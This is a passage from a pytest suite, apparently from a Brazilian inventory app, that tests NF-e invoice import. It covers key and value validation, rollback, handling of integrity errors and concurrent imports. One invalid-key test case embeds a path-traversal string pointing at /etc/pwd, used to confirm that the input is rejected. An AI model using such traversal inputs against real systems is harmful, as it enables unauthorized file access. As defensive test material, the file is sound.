"""
Suíte de Integridade Transacional, Validação, Concorrência e Proteção XML (NFE-IMPORT-SEC-01-A).

Cobertura com dados 100% fictícios e banco/storage isolados:
- Validação estrita da chave NF-e (44 dígitos numéricos) em POST /api/nfe/importar
- Validação de quantidade_comercial > 0, fator_conversao > 0 (sem mascarar para 1.0),
  valor_unitario >= 0, valor_total >= 0 e rejeição de NaN/Infinity/-Infinity
- Rejeição de produto inativo (ativo=False) e produto tipo SERVICO
- Atomicidade e rollback completo em falha no meio do loop de itens
- Deduplicação de vínculos De-Para com mesmo codigo_fornecedor repetido na mesma NF-e
- Tratamento controlado de IntegrityError (HTTP 409) sem mascarar erros genéricos
- Concorrência real (threads com Barrier): duplicidade da mesma chave e atualização do mesmo produto
- Lock determinístico anti-deadlock (ORDER BY id + with_for_update) em PostgreSQL
- Proteção contra sobrescrita de XML de NF-e já importada + log warning em falha de storage
- validate_magic_bytes_xml em buffer completo (> 2048 bytes) e nItem inválido no parser
- Regressão funcional ponta a ponta: preview -> De-Para -> importar -> histórico -> download-xml
"""

import json
import math
import threading
import uuid
from unittest.mock import MagicMock, patch

import pytest
from fastapi import HTTPException
from fastapi.testclient import TestClient
from pydantic import ValidationError
from sqlalchemy.exc import IntegrityError

from app.database import SessionLocal
from app.main import app
from app.models.empresa import Empresa
from app.models.estoque import MovimentacaoEstoque
from app.models.nfe import ItemNfeImportada, NfeImportada, ProdutoVinculoXML
from app.models.produto import Produto
from app.models.user import User, UserRole
from app.routers.nfe import create_or_update_vinculo, importar_nfe
from app.schemas.nfe import ItemNfeImportarRequest, NfeImportarRequest, ProdutoVinculoCreate
from app.security import create_access_token, hash_password
from app.services.nfe_parser import NfeParserError, parse_nfe_xml
from app.services.storage_service import storage_service
from app.utils.security_upload import validate_magic_bytes_xml
from tests.conftest import assert_isolated_test_database

client = TestClient(app)


def _new_chave(seq: int) -> str:
    chave = f"3526129999999900019955001{seq:09d}10{seq:08d}"
    assert len(chave) == 44
    return chave


def _build_nfe_xml(chave: str, n_nf: str = "500", n_item_1: str = "1", c_prod: str = "FORN-001", extra_before_root: str = "") -> bytes:
    xml_str = f"""<?xml version="1.0" encoding="UTF-8"?>
{extra_before_root}<nfeProc versao="4.00" xmlns="http://www.portalfiscal.inf.br/nfe">
  <NFe>
    <infNFe Id="NFe{chave}" versao="4.00">
      <ide>
        <cUF>35</cUF>
        <cNF>00000500</cNF>
        <natOp>VENDA</natOp>
        <mod>55</mod>
        <serie>1</serie>
        <nNF>{n_nf}</nNF>
        <dhEmi>2026-12-01T10:00:00-03:00</dhEmi>
        <tpNF>1</tpNF>
      </ide>
      <emit>
        <CNPJ>99888777000166</CNPJ>
        <xNome>Fornecedor Integridade LTDA</xNome>
        <enderEmit><UF>SP</UF></enderEmit>
      </emit>
      <dest>
        <CNPJ>11222333000144</CNPJ>
        <xNome>Empresa Teste Integridade</xNome>
      </dest>
      <det nItem="{n_item_1}">
        <prod>
          <cProd>{c_prod}</cProd>
          <cEAN>SEM GTIN</cEAN>
          <xProd>PRODUTO INTEGRIDADE TESTE</xProd>
          <NCM>22021000</NCM>
          <CFOP>5102</CFOP>
          <uCom>CX</uCom>
          <qCom>3.0000</qCom>
          <vUnCom>20.0000</vUnCom>
          <vProd>60.00</vProd>
        </prod>
      </det>
      <total>
        <ICMSTot><vNF>60.00</vNF></ICMSTot>
      </total>
    </infNFe>
  </NFe>
</nfeProc>"""
    return xml_str.encode("utf-8")


def _make_headers(user: User) -> dict:
    role_val = user.role.value if hasattr(user.role, "value") else str(user.role)
    token = create_access_token(
        data={
            "sub": user.email,
            "user_id": user.id,
            "role": role_val,
            "empresa_id": user.empresa_id,
        }
    )
    return {"Authorization": f"Bearer {token}"}


@pytest.fixture(scope="module")
def integrity_ctx():
    """Cria empresa, owner e catálogo variado (ativo, secundário, inativo e serviço) isolados."""
    assert_isolated_test_database()
    db = SessionLocal()
    uid = uuid.uuid4().hex[:10]
    cnpj_emp = f"{uuid.uuid4().int % 10**14:014d}"
    cpf_emp = f"{uuid.uuid4().int % 10**11:011d}"

    try:
        empresa = Empresa(
            nome_empresarial=f"EMPRESA INTEGRIDADE NFE {uid}",
            nome_fantasia=f"Integridade NFE {uid}",
            cnpj=cnpj_emp,
            cpf_proprietario=cpf_emp,
            email=f"emp_int_{uid}@example.com",
            ativo=True,
        )
        db.add(empresa)
        db.commit()
        db.refresh(empresa)

        owner = User(
            empresa_id=empresa.id,
            nome="Owner Integridade",
            email=f"owner_int_{uid}@example.com",
            hashed_password=hash_password("SenhaIntegridade!123"),
            role=UserRole.OWNER,
            must_change_password=False,
            ativo=True,
        )
        db.add(owner)
        db.commit()
        db.refresh(owner)

        prod_ativo = Produto(
            empresa_id=empresa.id,
            nome=f"Refrigerante Lata {uid}",
            tipo="PRODUTO",
            preco_venda=6.0,
            custo_unitario=2.5,
            quantidade_estoque=10.0,
            ativo=True,
        )
        prod_sec = Produto(
            empresa_id=empresa.id,
            nome=f"Salgado Assado {uid}",
            tipo="PRODUTO",
            preco_venda=8.0,
            custo_unitario=3.0,
            quantidade_estoque=5.0,
            ativo=True,
        )
        prod_inativo = Produto(
            empresa_id=empresa.id,
            nome=f"Produto Inativo {uid}",
            tipo="PRODUTO",
            preco_venda=10.0,
            custo_unitario=4.0,
            quantidade_estoque=15.0,
            ativo=False,
        )
        prod_servico = Produto(
            empresa_id=empresa.id,
            nome=f"Entrega Expressa {uid}",
            tipo="SERVICO",
            preco_venda=12.0,
            custo_unitario=0.0,
            quantidade_estoque=0.0,
            ativo=True,
        )
        db.add_all([prod_ativo, prod_sec, prod_inativo, prod_servico])
        db.commit()
        for p in (prod_ativo, prod_sec, prod_inativo, prod_servico):
            db.refresh(p)

        empresa_id = empresa.id
        owner_id = owner.id
        prod_ativo_id = prod_ativo.id
        prod_sec_id = prod_sec.id
        prod_inativo_id = prod_inativo.id
        prod_servico_id = prod_servico.id
        headers = _make_headers(owner)
        db.expunge(empresa)
        db.expunge(owner)

        return {
            "empresa": empresa,
            "empresa_id": empresa_id,
            "owner": owner,
            "owner_id": owner_id,
            "headers": headers,
            "prod_ativo_id": prod_ativo_id,
            "prod_sec_id": prod_sec_id,
            "prod_inativo_id": prod_inativo_id,
            "prod_servico_id": prod_servico_id,
        }
    finally:
        db.close()


def _valid_import_payload(chave: str, itens: list, valor_total: float = 100.0) -> dict:
    return {
        "chave_acesso": chave,
        "numero_nota": "500",
        "serie": "1",
        "data_emissao": "2026-12-01T10:00:00-03:00",
        "valor_total": valor_total,
        "fornecedor_cnpj": "99888777000166",
        "fornecedor_nome": "Fornecedor Integridade LTDA",
        "fornecedor_uf": "SP",
        "itens": itens,
    }


def _valid_item(produto_id: int, codigo_fornecedor: str = "COD-001", **overrides) -> dict:
    base = {
        "produto_id": produto_id,
        "codigo_fornecedor": codigo_fornecedor,
        "descricao_fornecedor": "Item Teste",
        "unidade_comercial": "UN",
        "quantidade_comercial": 2.0,
        "fator_conversao": 1.0,
        "valor_unitario": 10.0,
        "valor_total": 20.0,
        "atualizar_custo": True,
        "atualizar_vinculo": True,
    }
    base.update(overrides)
    return base


# ==============================================================================
# 1. VALIDAÇÃO: CHAVE NF-e, QUANTIDADES, FATORES, VALORES E PRODUTOS
# ==============================================================================

@pytest.mark.parametrize("bad_key", [
    "",
    "   ",
    "1234567890",
    "352612999999990001995500100000050010000005009",
    "3526129999999900019955001000000500100000050A",
    "3526129999999900019955001000000500../etc/pwd",
    "A" * 44,
])
def test_importar_rejeita_chaves_nfe_invalidas_com_400(integrity_ctx, bad_key):
    payload = _valid_import_payload(
        bad_key,
        [_valid_item(integrity_ctx["prod_ativo_id"])],
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 400
    assert "44 dígitos" in res.json()["detail"]


@pytest.mark.parametrize("field,bad_val", [
    ("quantidade_comercial", 0.0),
    ("quantidade_comercial", -5.0),
    ("fator_conversao", 0.0),
    ("fator_conversao", -2.0),
    ("valor_unitario", -0.01),
    ("valor_total", -10.0),
])
def test_importar_rejeita_valores_invalidos_no_item(integrity_ctx, field, bad_val):
    chave = _new_chave(1001)
    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_ativo_id"], **{field: bad_val})],
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 422


@pytest.mark.parametrize("bad_str_num", ["NaN", "Infinity", "-Infinity"])
def test_importar_rejeita_valores_nao_finitos_json_e_schema(integrity_ctx, bad_str_num):
    chave = _new_chave(1002)
    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_ativo_id"])],
    )
    # Envia JSON bruto com NaN/Infinity (ou verifica rejeição no Pydantic e no router)
    raw_json = json.dumps(payload).replace("2.0", bad_str_num, 1)
    headers = {**integrity_ctx["headers"], "Content-Type": "application/json"}
    res = client.post("/api/nfe/importar", content=raw_json, headers=headers)
    assert res.status_code == 422

    with pytest.raises(ValidationError):
        ItemNfeImportarRequest(
            produto_id=integrity_ctx["prod_ativo_id"],
            codigo_fornecedor="X",
            quantidade_comercial=float(bad_str_num),
            fator_conversao=1.0,
            valor_unitario=1.0,
            valor_total=1.0,
        )


def test_importar_rejeita_valor_total_nota_negativo_e_nao_finito(integrity_ctx):
    chave = _new_chave(1003)
    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_ativo_id"])],
        valor_total=-1.0,
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 422

    with pytest.raises(ValidationError):
        NfeImportarRequest(
            chave_acesso=chave,
            numero_nota="1",
            valor_total=math.inf,
            fornecedor_cnpj="99888777000166",
            fornecedor_nome="Fornecedor",
            itens=[ItemNfeImportarRequest(**_valid_item(integrity_ctx["prod_ativo_id"]))],
        )


@pytest.mark.parametrize("bad_fator", [0.0, -1.5, None])
def test_vinculo_rejeita_fator_conversao_invalido_sem_mascarar(integrity_ctx, bad_fator):
    payload = {
        "fornecedor_cnpj": "99888777000166",
        "fornecedor_nome": "Fornecedor Teste",
        "codigo_fornecedor": "COD-FATOR-BAD",
        "produto_id": integrity_ctx["prod_ativo_id"],
        "fator_conversao": bad_fator,
    }
    res = client.post("/api/nfe/vinculos", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 422

    # Defesa em profundidade direta no router (mesmo se construído com model_construct)
    db = SessionLocal()
    try:
        req_bypass = ProdutoVinculoCreate.model_construct(
            fornecedor_cnpj="99888777000166",
            fornecedor_nome="Fornecedor",
            codigo_fornecedor="COD-FATOR-BAD",
            produto_id=integrity_ctx["prod_ativo_id"],
            fator_conversao=0.0 if bad_fator is None else bad_fator,
        )
        with pytest.raises(HTTPException) as exc_info:
            create_or_update_vinculo(
                req=req_bypass,
                db=db,
                current_user=integrity_ctx["owner"],
                empresa=integrity_ctx["empresa"],
            )
        assert exc_info.value.status_code == 400
    finally:
        db.close()


def test_importar_rejeita_produto_inativo_sem_alterar_estoque(integrity_ctx):
    chave = _new_chave(1004)
    db = SessionLocal()
    try:
        antes = db.query(Produto).filter(Produto.id == integrity_ctx["prod_inativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_inativo_id"], codigo_fornecedor="INAT-01")],
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 400
    assert "inativo" in res.json()["detail"].lower()

    db = SessionLocal()
    try:
        depois = db.query(Produto).filter(Produto.id == integrity_ctx["prod_inativo_id"]).one().quantidade_estoque
        assert depois == antes
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == chave).count() == 0
    finally:
        db.close()


def test_importar_rejeita_produto_servico_sem_alterar_estoque(integrity_ctx):
    chave = _new_chave(1005)
    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_servico_id"], codigo_fornecedor="SERV-01")],
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 400
    assert "serviço" in res.json()["detail"].lower()

    db = SessionLocal()
    try:
        srv = db.query(Produto).filter(Produto.id == integrity_ctx["prod_servico_id"]).one()
        assert srv.quantidade_estoque == 0.0
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == chave).count() == 0
    finally:
        db.close()


# ==============================================================================
# 2. ATOMICIDADE, ROLLBACK, VÍNCULOS REPETIDOS, INTEGRITYERROR E CONCORRÊNCIA
# ==============================================================================

@pytest.mark.parametrize("failing_item_factory,expected_status", [
    (lambda ctx: _valid_item(99999999, codigo_fornecedor="FAIL-404"), 404),
    (lambda ctx: _valid_item(ctx["prod_inativo_id"], codigo_fornecedor="FAIL-INAT"), 400),
    (lambda ctx: _valid_item(ctx["prod_servico_id"], codigo_fornecedor="FAIL-SERV"), 400),
])
def test_rollback_completo_quando_segundo_item_falha(integrity_ctx, failing_item_factory, expected_status):
    # Usa chave única por parametrização
    chave = f"3526129999999900019955001{uuid.uuid4().int % 10**19:019d}"[:44]

    db = SessionLocal()
    try:
        prod1_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one()
        est_before = prod1_before.quantidade_estoque
        custo_before = prod1_before.custo_unitario
        movs_before = db.query(MovimentacaoEstoque).filter(
            MovimentacaoEstoque.empresa_id == integrity_ctx["empresa"].id
        ).count()
        vinculos_before = db.query(ProdutoVinculoXML).filter(
            ProdutoVinculoXML.empresa_id == integrity_ctx["empresa"].id
        ).count()
    finally:
        db.close()

    payload = _valid_import_payload(
        chave,
        [
            _valid_item(integrity_ctx["prod_ativo_id"], codigo_fornecedor="RB-ITEM-1", quantidade_comercial=5.0, valor_unitario=99.0),
            failing_item_factory(integrity_ctx),
        ],
    )
    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == expected_status

    db = SessionLocal()
    try:
        prod1_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one()
        assert prod1_after.quantidade_estoque == est_before
        assert prod1_after.custo_unitario == custo_before
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == chave).count() == 0
        assert db.query(ItemNfeImportada).join(NfeImportada).filter(NfeImportada.chave_acesso == chave).count() == 0
        assert db.query(MovimentacaoEstoque).filter(
            MovimentacaoEstoque.empresa_id == integrity_ctx["empresa"].id
        ).count() == movs_before
        assert db.query(ProdutoVinculoXML).filter(
            ProdutoVinculoXML.empresa_id == integrity_ctx["empresa"].id
        ).count() == vinculos_before
    finally:
        db.close()


def test_codigo_fornecedor_repetido_na_mesma_nfe_nao_duplica_vinculo(integrity_ctx):
    chave = _new_chave(2010)
    cod_rep = f"COD-REP-{uuid.uuid4().hex[:6]}"

    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    payload = _valid_import_payload(
        chave,
        [
            _valid_item(
                integrity_ctx["prod_ativo_id"],
                codigo_fornecedor=cod_rep,
                quantidade_comercial=2.0,
                fator_conversao=3.0,
                valor_unitario=15.0,
                valor_total=30.0,
                atualizar_vinculo=True,
            ),
            _valid_item(
                integrity_ctx["prod_ativo_id"],
                codigo_fornecedor=cod_rep,
                quantidade_comercial=4.0,
                fator_conversao=3.0,
                valor_unitario=15.0,
                valor_total=60.0,
                atualizar_vinculo=True,
            ),
        ],
        valor_total=90.0,
    )

    res = client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
    assert res.status_code == 201, res.text
    data = res.json()
    assert data["total_itens_processados"] == 2

    db = SessionLocal()
    try:
        prod_after = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one()
        # 2*3 + 4*3 = +18 unidades
        assert prod_after.quantidade_estoque == round(est_before + 18.0, 4)
        vinculos = db.query(ProdutoVinculoXML).filter(
            ProdutoVinculoXML.empresa_id == integrity_ctx["empresa"].id,
            ProdutoVinculoXML.codigo_fornecedor == cod_rep,
        ).all()
        assert len(vinculos) == 1
        assert vinculos[0].fator_conversao == 3.0

        movs = db.query(MovimentacaoEstoque).filter(
            MovimentacaoEstoque.empresa_id == integrity_ctx["empresa"].id,
            MovimentacaoEstoque.observacao.contains(chave),
        ).all()
        assert len(movs) == 2
    finally:
        db.close()


class _FakePgDiag:
    def __init__(self, constraint_name: str | None = None):
        self.constraint_name = constraint_name


class _FakePgOrig(Exception):
    def __init__(
        self,
        message: str,
        pgcode: str | None = None,
        sqlstate: str | None = None,
        constraint_name: str | None = None,
    ):
        super().__init__(message)
        self.pgcode = pgcode
        self.sqlstate = sqlstate
        self.diag = _FakePgDiag(constraint_name) if constraint_name is not None else None


def _build_r4_import_req(integrity_ctx, seq: int, cprod: str = "INT-ERR-01") -> NfeImportarRequest:
    return NfeImportarRequest(
        **_valid_import_payload(
            _new_chave(seq),
            [_valid_item(integrity_ctx["prod_ativo_id"], codigo_fornecedor=cprod)],
        )
    )


def _build_r4_vinculo_req(integrity_ctx, cprod: str = "INT-ERR-VINC") -> ProdutoVinculoCreate:
    return ProdutoVinculoCreate(
        fornecedor_cnpj="99888777000166",
        fornecedor_nome="Fornecedor Integridade LTDA",
        codigo_fornecedor=cprod,
        produto_id=integrity_ctx["prod_ativo_id"],
        fator_conversao=1.0,
    )


def test_r4_conflito_uq_empresa_nfe_chave_sqlite_retorna_409(integrity_ctx):
    req = _build_r4_import_req(integrity_ctx, 2020)
    db = SessionLocal()
    try:
        orig = Exception("UNIQUE constraint failed: nfe_importadas.empresa_id, nfe_importadas.chave_acesso")
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig)):
                with pytest.raises(HTTPException) as exc_info:
                    importar_nfe(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        assert exc_info.value.status_code == 409
        assert "já foi registrada" in exc_info.value.detail
        rollback_spy.assert_called_once()
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == req.chave_acesso).count() == 0
    finally:
        db.close()


def test_r4_conflito_uq_empresa_nfe_chave_postgres_retorna_409(integrity_ctx):
    req = _build_r4_import_req(integrity_ctx, 2021)
    db = SessionLocal()
    try:
        orig = _FakePgOrig(
            'duplicate key value violates unique constraint "uq_empresa_nfe_chave"',
            pgcode="23505",
            constraint_name="uq_empresa_nfe_chave",
        )
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig)):
                with pytest.raises(HTTPException) as exc_info:
                    importar_nfe(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        assert exc_info.value.status_code == 409
        assert "já foi registrada" in exc_info.value.detail
        rollback_spy.assert_called_once()
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == req.chave_acesso).count() == 0
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory", [
    pytest.param(
        lambda: Exception(
            "UNIQUE constraint failed: produtos_vinculo_xml.empresa_id, "
            "produtos_vinculo_xml.fornecedor_cnpj, produtos_vinculo_xml.codigo_fornecedor"
        ),
        id="sqlite",
    ),
    pytest.param(
        lambda: _FakePgOrig(
            'duplicate key value violates unique constraint "uq_empresa_fornecedor_cprod"',
            pgcode="23505",
            constraint_name="uq_empresa_fornecedor_cprod",
        ),
        id="postgres",
    ),
])
def test_r4_conflito_uq_empresa_fornecedor_cprod_importar_nfe_retorna_409(integrity_ctx, orig_factory):
    req = _build_r4_import_req(integrity_ctx, 2022)
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(HTTPException) as exc_info:
                    importar_nfe(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        assert exc_info.value.status_code == 409
        assert "vínculo" in exc_info.value.detail.lower()
        rollback_spy.assert_called_once()
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == req.chave_acesso).count() == 0
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory", [
    pytest.param(
        lambda: Exception(
            "UNIQUE constraint failed: produtos_vinculo_xml.empresa_id, "
            "produtos_vinculo_xml.fornecedor_cnpj, produtos_vinculo_xml.codigo_fornecedor"
        ),
        id="sqlite",
    ),
    pytest.param(
        lambda: _FakePgOrig(
            'duplicate key value violates unique constraint "uq_empresa_fornecedor_cprod"',
            pgcode="23505",
            constraint_name="uq_empresa_fornecedor_cprod",
        ),
        id="postgres",
    ),
])
def test_r4_conflito_uq_empresa_fornecedor_cprod_vinculo_retorna_409(integrity_ctx, orig_factory):
    cprod = f"R4-VINC-{uuid.uuid4().hex[:6]}"
    req = _build_r4_vinculo_req(integrity_ctx, cprod=cprod)
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(HTTPException) as exc_info:
                    create_or_update_vinculo(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        assert exc_info.value.status_code == 409
        assert "vínculo" in exc_info.value.detail.lower()
        rollback_spy.assert_called_once()
        assert db.query(ProdutoVinculoXML).filter(ProdutoVinculoXML.codigo_fornecedor == cprod).count() == 0
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory", [
    pytest.param(lambda: Exception("NOT NULL constraint failed: nfe_importadas.chave_acesso"), id="sqlite"),
    pytest.param(
        lambda: _FakePgOrig(
            'null value in column "chave_acesso" of relation "nfe_importadas" violates not-null constraint',
            pgcode="23502",
        ),
        id="postgres",
    ),
])
def test_r4_not_null_nfe_chave_acesso_nao_mascara_409(integrity_ctx, orig_factory):
    req = _build_r4_import_req(integrity_ctx, 2023)
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(IntegrityError):
                    importar_nfe(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        rollback_spy.assert_called_once()
        assert db.query(NfeImportada).filter(NfeImportada.chave_acesso == req.chave_acesso).count() == 0
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory,use_vinculo_endpoint", [
    pytest.param(lambda: Exception("NOT NULL constraint failed: produtos_vinculo_xml.codigo_fornecedor"), False, id="sqlite_codigo_fornecedor_importar"),
    pytest.param(
        lambda: _FakePgOrig(
            'null value in column "codigo_fornecedor" of relation "produtos_vinculo_xml" violates not-null constraint',
            pgcode="23502",
        ),
        False,
        id="pg_codigo_fornecedor_importar",
    ),
    pytest.param(lambda: Exception("NOT NULL constraint failed: produtos_vinculo_xml.fornecedor_cnpj"), True, id="sqlite_fornecedor_cnpj_vinculo"),
    pytest.param(
        lambda: _FakePgOrig(
            'null value in column "fornecedor_cnpj" of relation "produtos_vinculo_xml" violates not-null constraint',
            pgcode="23502",
        ),
        True,
        id="pg_fornecedor_cnpj_vinculo",
    ),
])
def test_r4_not_null_vinculo_colunas_relacionadas_nao_mascara_409(integrity_ctx, orig_factory, use_vinculo_endpoint):
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(IntegrityError):
                    if use_vinculo_endpoint:
                        create_or_update_vinculo(
                            req=_build_r4_vinculo_req(integrity_ctx, cprod="NN-VINC"),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
                    else:
                        importar_nfe(
                            req=_build_r4_import_req(integrity_ctx, 2024),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
        rollback_spy.assert_called_once()
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory,use_vinculo_endpoint", [
    pytest.param(
        lambda: _FakePgOrig(
            'insert or update on table "nfe_importadas" violates foreign key constraint "fk_nfe_importadas_empresa" (chave_acesso)',
            pgcode="23503",
            constraint_name="fk_nfe_importadas_empresa",
        ),
        False,
        id="fk_nfe_importadas",
    ),
    pytest.param(
        lambda: _FakePgOrig(
            'insert or update on table "produtos_vinculo_xml" violates foreign key constraint "fk_vinculo_produto" (codigo_fornecedor)',
            pgcode="23503",
            constraint_name="fk_vinculo_produto",
        ),
        True,
        id="fk_produtos_vinculo_xml",
    ),
])
def test_r4_fk_violation_pgcode_23503_nao_mascara_409(integrity_ctx, orig_factory, use_vinculo_endpoint):
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(IntegrityError):
                    if use_vinculo_endpoint:
                        create_or_update_vinculo(
                            req=_build_r4_vinculo_req(integrity_ctx, cprod="FK-VINC"),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
                    else:
                        importar_nfe(
                            req=_build_r4_import_req(integrity_ctx, 2025),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
        rollback_spy.assert_called_once()
    finally:
        db.close()


@pytest.mark.parametrize("orig_factory,use_vinculo_endpoint", [
    pytest.param(
        lambda: _FakePgOrig(
            'new row for relation "nfe_importadas" violates check constraint "ck_nfe_chave_acesso"',
            pgcode="23514",
            constraint_name="ck_nfe_chave_acesso",
        ),
        False,
        id="check_chave_acesso",
    ),
    pytest.param(
        lambda: _FakePgOrig(
            'new row for relation "produtos_vinculo_xml" violates check constraint "ck_vinculo_codigo_fornecedor"',
            pgcode="23514",
            constraint_name="ck_vinculo_codigo_fornecedor",
        ),
        True,
        id="check_codigo_fornecedor",
    ),
])
def test_r4_check_violation_pgcode_23514_nao_mascara_409(integrity_ctx, orig_factory, use_vinculo_endpoint):
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=IntegrityError("INSERT", {}, orig_factory())):
                with pytest.raises(IntegrityError):
                    if use_vinculo_endpoint:
                        create_or_update_vinculo(
                            req=_build_r4_vinculo_req(integrity_ctx, cprod="CK-VINC"),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
                    else:
                        importar_nfe(
                            req=_build_r4_import_req(integrity_ctx, 2026),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
        rollback_spy.assert_called_once()
    finally:
        db.close()


@pytest.mark.parametrize("case_kind", ["orig_none", "opaco_sem_unicidade", "pg_23505_outra_constraint"])
def test_r4_integrity_error_orig_none_ou_opaco_nao_mascara_409(integrity_ctx, case_kind):
    req = _build_r4_import_req(integrity_ctx, 2027)
    if case_kind == "orig_none":
        exc = IntegrityError(
            "INSERT INTO nfe_importadas (empresa_id, chave_acesso) VALUES (1, '123')",
            {},
            Exception("placeholder"),
        )
        exc.orig = None
    elif case_kind == "opaco_sem_unicidade":
        exc = IntegrityError(
            "INSERT",
            {},
            Exception("constraint failed involving nfe_importadas.empresa_id and nfe_importadas.chave_acesso"),
        )
    else:
        exc = IntegrityError(
            "INSERT",
            {},
            _FakePgOrig(
                'duplicate key value violates unique constraint "uq_produtos_empresa_nome"',
                pgcode="23505",
                constraint_name="uq_produtos_empresa_nome",
            ),
        )

    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=exc):
                with pytest.raises(IntegrityError):
                    importar_nfe(
                        req=req,
                        db=db,
                        current_user=integrity_ctx["owner"],
                        empresa=integrity_ctx["empresa"],
                    )
        rollback_spy.assert_called_once()
    finally:
        db.close()


@pytest.mark.parametrize("use_vinculo_endpoint", [False, True], ids=["importar_nfe", "create_or_update_vinculo"])
def test_r4_erro_generico_runtime_error_nao_vira_409(integrity_ctx, use_vinculo_endpoint):
    db = SessionLocal()
    try:
        with patch.object(db, "rollback", wraps=db.rollback) as rollback_spy:
            with patch.object(db, "commit", side_effect=RuntimeError("Falha transitória de rede no commit")):
                with pytest.raises(RuntimeError):
                    if use_vinculo_endpoint:
                        create_or_update_vinculo(
                            req=_build_r4_vinculo_req(integrity_ctx, cprod="GEN-VINC"),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
                    else:
                        importar_nfe(
                            req=_build_r4_import_req(integrity_ctx, 2028),
                            db=db,
                            current_user=integrity_ctx["owner"],
                            empresa=integrity_ctx["empresa"],
                        )
        rollback_spy.assert_called_once()
    finally:
        db.close()


def test_concorrencia_duas_importacoes_simultaneas_mesma_chave(integrity_ctx):
    chave = _new_chave(2030)
    db = SessionLocal()
    try:
        est_before = db.query(Produto).filter(Produto.id == integrity_ctx["prod_ativo_id"]).one().quantidade_estoque
    finally:
        db.close()

    payload = _valid_import_payload(
        chave,
        [_valid_item(integrity_ctx["prod_ativo_id"], codigo_fornecedor="RACE-CHAVE", quantidade_comercial=7.0)],
    )
    barrier = threading.Barrier(2)
    statuses = []
    errors = []
    lock = threading.Lock()

    def worker():
        local_client = TestClient(app)
        barrier.wait(timeout=5)
        try:
            r = local_client.post("/api/nfe/importar", json=payload, headers=integrity_ctx["headers"])
            with lock:
                statuses.append(r.status_code)
        except Exception as exc:
            with lock:
                errors.append(str(exc))

